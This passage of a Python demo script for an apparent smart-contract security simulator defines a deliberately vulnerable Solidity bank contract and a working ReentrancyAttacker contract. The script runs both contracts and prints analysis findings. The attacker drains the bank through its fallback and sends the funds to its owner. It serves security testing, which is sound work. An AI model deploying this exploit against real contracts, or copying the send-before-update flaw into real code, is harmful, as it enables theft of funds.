                        balances[msg.sender] += msg.value;
                    }

                    function withdraw(uint256 amount) public {
                        require(balances[msg.sender] >= amount, "Insufficient balance");

                        // 漏洞：先发送资金，后更新余额
                        (bool success, ) = msg.sender.call{value: amount}("");
                        require(success, "Transfer failed");

                        balances[msg.sender] -= amount;
                    }

                    function getBalance() public view returns (uint256) {
                        return address(this).balance;
                    }
                }
                """
            },
        )

        attacker_contract = ContractModel(
            id="attacker_contract",
            name="ReentrancyAttacker",
            language=ContractLanguage.SOLIDITY,
            source_code={
                "ReentrancyAttacker.sol": """
                // SPDX-License-Identifier: MIT
                pragma solidity ^0.8.0;

                interface IVulnerableBank {
                    function deposit() external payable;
                    function withdraw(uint256 amount) external;
                    function getBalance() external view returns (uint256);
                }

                contract ReentrancyAttacker {
                    IVulnerableBank public bank;
                    uint256 public initialDeposit;
                    address public owner;

                    constructor() {
                        owner = msg.sender;
                    }

                    function attack(address bankAddress) public payable {
                        require(msg.value > 0, "Need ETH to attack");
                        bank = IVulnerableBank(bankAddress);
                        initialDeposit = msg.value;

                        // 存入资金
                        bank.deposit{value: msg.value}();

                        // 取款触发重入攻击
                        bank.withdraw(initialDeposit);

                        // 攻击结束后取出所有资金
                        uint256 balance = address(this).balance;
                        (bool success, ) = owner.call{value: balance}("");
                        require(success, "Transfer to owner failed");
                    }

                    // 接收资金的回退函数，触发重入攻击
                    receive() external payable {
                        uint256 bankBalance = bank.getBalance();
                        uint256 attackerBalance = address(this).balance;

                        // 如果银行还有资金，继续攻击
                        if (bankBalance >= initialDeposit) {
                            bank.withdraw(initialDeposit);
                        }
                    }

                    function getBalance() public view returns (uint256) {
                        return address(this).balance;
                    }
                }
                """
            },
        )

        # 创建重入攻击场景
        scenario = ScenarioFactory.create_reentrancy_attack_scenario(
            vuln_contract, attacker_contract
        )

        # 创建多合约模拟器
        simulator = MultiContractSimulator()
        await simulator.initialize()

        # 运行场景
        result = await simulator.run_scenario(scenario)

        # 打印结果
        print(f"场景执行结果: {'成功' if result.success else '失败'}")
        if result.error:
            print(f"错误: {result.error}")

        # 执行分析
        findings = await simulator.analyze_scenario(result)

        # 打印发现
        print(f"发现安全问题: {len(findings)}")
        for i, finding in enumerate(findings):
            print(f"发现 {i + 1}: {finding.title} - {finding.severity.name}")

    # 运行示例
    asyncio.run(main())
